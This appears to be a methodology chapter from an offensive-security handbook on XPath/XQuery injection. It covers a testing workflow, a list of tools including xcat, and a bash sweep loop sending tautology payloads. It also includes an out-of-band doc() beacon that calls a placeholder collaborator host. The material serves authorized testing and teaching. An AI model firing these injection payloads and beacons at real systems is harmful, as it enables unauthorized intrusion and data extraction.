# Methodology & Tooling

A repeatable workflow for finding and exploiting XPath/XQuery injection, plus the tools
that automate the slow parts. Works for one app or a wide bug-bounty scope. Legend:
`‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## End-to-end workflow

### 1. Map the attack surface
- Proxy everything through **Burp** (or Caido/ZAP). Browse logged-in and out; let proxy
  history build.
- Flag XML-smelling endpoints: SOAP/WSDL, `Content-Type: */xml`, RSS/Atom, catalogue &
  search, legacy login forms, anything that takes an XML/JSON body it may store as XML,
  and admin/report features backed by XML config. Native XML DB tells (eXist-db REST,
  BaseX RESTXQ, MarkLogic ports 8000–8002).
- Inventory every input that could reach a query: query/POST params, JSON/XML field
  values, SOAP parameters, headers (`User-Agent`, `Referer`, custom), cookies, path
  segments used as lookup keys.

### 2. Detect
- Inject the metachar probes (`03` §A) one at a time per parameter; watch for XPath-shaped
  errors (`02` §2) and result-set changes.
- `'` breaks + `''` repairs ⇒ string literal. Set grows/shrinks with `or 1=1`/`or 1=2` ⇒
  predicate injection. No error but TRUE/FALSE pages differ ⇒ boolean-blind.
- Nothing visible ⇒ fire the OOB/timing confirm (`03` §A8) before concluding "not
  injectable".

### 3. Classify context + fingerprint engine
- Identify the context (`02` §3) from which metachar breaks it.
- Fingerprint XPath 1.0 vs 2.0+/XQuery (`01` §3): probe `lower-case('A')`,
  `string-to-codepoints('A')`, `doc-available('x')`. This decides whether `05`'s
  SSRF/file/RCE surface is open.

### 4. Pick the channel + break out
- Node set renders → in-band union (`03` §C, `06`).
- Boolean behaviour → oracle + char-walk (`04`).
- Silent + 2.0+ → OOB `doc()` (`05` §3).
- Silent + no egress → timing (`04` §7).

### 5. Extract + escalate
- Map the tree (`03` §D), extract the target value(s) (`04`), then escalate: auth bypass,
  full dump, SSRF/file/RCE on 2.0+ (`06`).

### 6. Document
- Minimal reproducible PoC, raw request/response, channel+engine, impact, remediation
  (`06` checklist).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater for breakout crafting; **Intruder** for the char-walk
  (payload position on `‹c›`/`‹n›`/`‹mid›`, grep-match the TRUE discriminator); **Turbo
  Intruder** for fast blind loops; **Collaborator** for OOB `doc()` confirmation and
  exfil. Match/replace to inject into headers.
- **Caido** / **ZAP** — same role; ZAP has an input-vector fuzzer.

### XPath-injection-specific automation
- **`xcat`** ★ — the dedicated XPath injection exploiter (`pip install xcat`). Give it the
  URL, the vulnerable parameter, and a **true condition** (`--true-string`/`--true-code`);
  it detects the injection type and feature set, then dumps the queried document — and
  other files, env vars, directories where the engine allows.
  ```
  xcat detect http://‹host›/ query query=Rogue --true-string=Lawyer
  xcat run    http://‹host›/ query query=Rogue --true-string=Lawyer --fast
  xcat run    http://‹host›/ query query=Rogue --true-string=Lawyer --oob=‹YOUR-IP›:‹PORT›
  xcat ip                      # your external IP for the OOB server
  xcat injections              # list injection types + their test expressions
  ```
  - `--headers=file` (cookies/auth), `--body=file` (POST), `--encode=form`,
    `--concurrency=N`, `--enable/--disable=‹feature›` to override auto-detection.
  - Auto-detects features it will exploit: `xpath-2`/`xpath-3`/`xpath-3.1`,
    `substring-search`, `codepoint-search`, `normalize-space`, `document-uri`, `base-uri`,
    `unparsed-text`, `doc-function`, `saxon`, `expath-file`, `oob-http`,
    `oob-entity-injection`, `environment-variables`. It prefers OOB/`doc()` when present
    (far faster than char-walking). Practice app: `github.com/orf/xcat_app`.
- **`xxxpwn`** / **`xxxpwn_smart`** — advanced blind XPath extractor; the `_smart` fork
  uses predictive text to cut requests.
- **`XmlChor`** — XPath injection exploitation tool (Python).
- **`xpath-blind-explorer`** — blind-extraction GUI/helper.

### Scanners / discovery
- **Nuclei** — templated checks for known XPath-injection endpoints/CVEs and error
  signatures.
- **`gf`/`qsreplace`/`arjun`/`x8`/`paramspider`** — parameter discovery to feed the probes
  across a wide scope.
- OWASP **ZAP** active scan includes an XPath injection rule (error + boolean based).

### Payload / reference sources
- PortSwigger XPath injection notes & cheat sheet; OWASP WSTG "Testing for XPath
  Injection"; PayloadsAllTheThings `XPATH Injection`; HackTricks XPath/XQuery pages.
- XPath/XQuery function references (`maxtoroq.github.io/xpath-ref`, W3C specs) — confirm a
  function exists in the target dialect before using it.
- Engine docs for RCE modules: BaseX `proc`/`file`, eXist-db `util`/`process`/`system`,
  MarkLogic `xdmp`.

---

## Scaling across a wide scope (bug bounty)

```
subdomains → live hosts → crawl + historical URLs → extract params
   → probe XML-smelling endpoints with '  "  ]  ')  and  1 or 1=1
   → bucket by signal: error / set-change / boolean-only / silent
   → in-band buckets: union-read (03 §C)
   → boolean buckets: xcat --true-string ...   (or Burp Intruder char-walk)
   → silent buckets: OOB doc() confirm (needs 2.0+) → xcat --oob
   → fingerprint engine on every hit → chase SSRF/file/RCE on 2.0+/XQuery
```

Example glue (detection sweep — **verify each hit manually**):
```bash
# fire a benign tautology vs its false twin; flag params whose response size changes
for p in $(cat params.txt); do
  t=$(curl -s "https://‹host›/search?$p=x%27%20or%20%271%27=%271" | wc -c)   # ' or '1'='1
  f=$(curl -s "https://‹host›/search?$p=x%27%20or%20%271%27=%272" | wc -c)   # ' or '1'='2
  [ "$t" != "$f" ] && echo "CANDIDATE: $p (true=$t false=$f)"
done
# then confirm context + execution by hand before reporting.
```

**Blind everywhere:** on 2.0+ suspects, drop an OOB `doc()` beacon
(`' and doc-available('http://‹ID›.oast.site/') or '1'='1`) into free-text fields and
headers across scope and watch your collaborator.

> ⚑ A scanner "XPath injection" hit or a response-size delta is a *candidate*, not a
> finding — classify context and prove execution/extraction by hand first. Keep all
> activity in the authorized scope, respect rate limits, extract only what proves impact,
> and never run destructive XQuery Update / command-exec payloads on live systems.
